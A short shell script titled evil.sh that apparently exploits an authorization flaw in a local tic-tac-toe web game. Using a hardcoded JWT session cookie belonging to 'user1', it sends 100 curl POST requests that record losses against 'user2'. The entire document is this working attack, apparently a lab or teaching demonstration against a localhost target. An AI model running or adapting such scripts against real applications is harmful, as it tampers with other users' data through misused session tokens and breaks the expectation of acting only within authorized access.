#!/bin/sh
#
# evil.sh - Add 100 losses to an user! 

user="user2"
num=100
result="lose"
tictacsession="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InVzZXIxIiwiaWF0IjoxNTYzNDc5MzIxLCJleHAiOjE1NjM0ODI5MjF9.SRVz09ZebGa875MilaV2bj4tjAdTWA14JTuArnUDOZM"

for i in `seq 1 $num`; do
    curl -s 'POST' -b "tictacsession=$tictacsession" 'http://localhost.:10005/game' --data-binary "user=$user&result=$result"
done
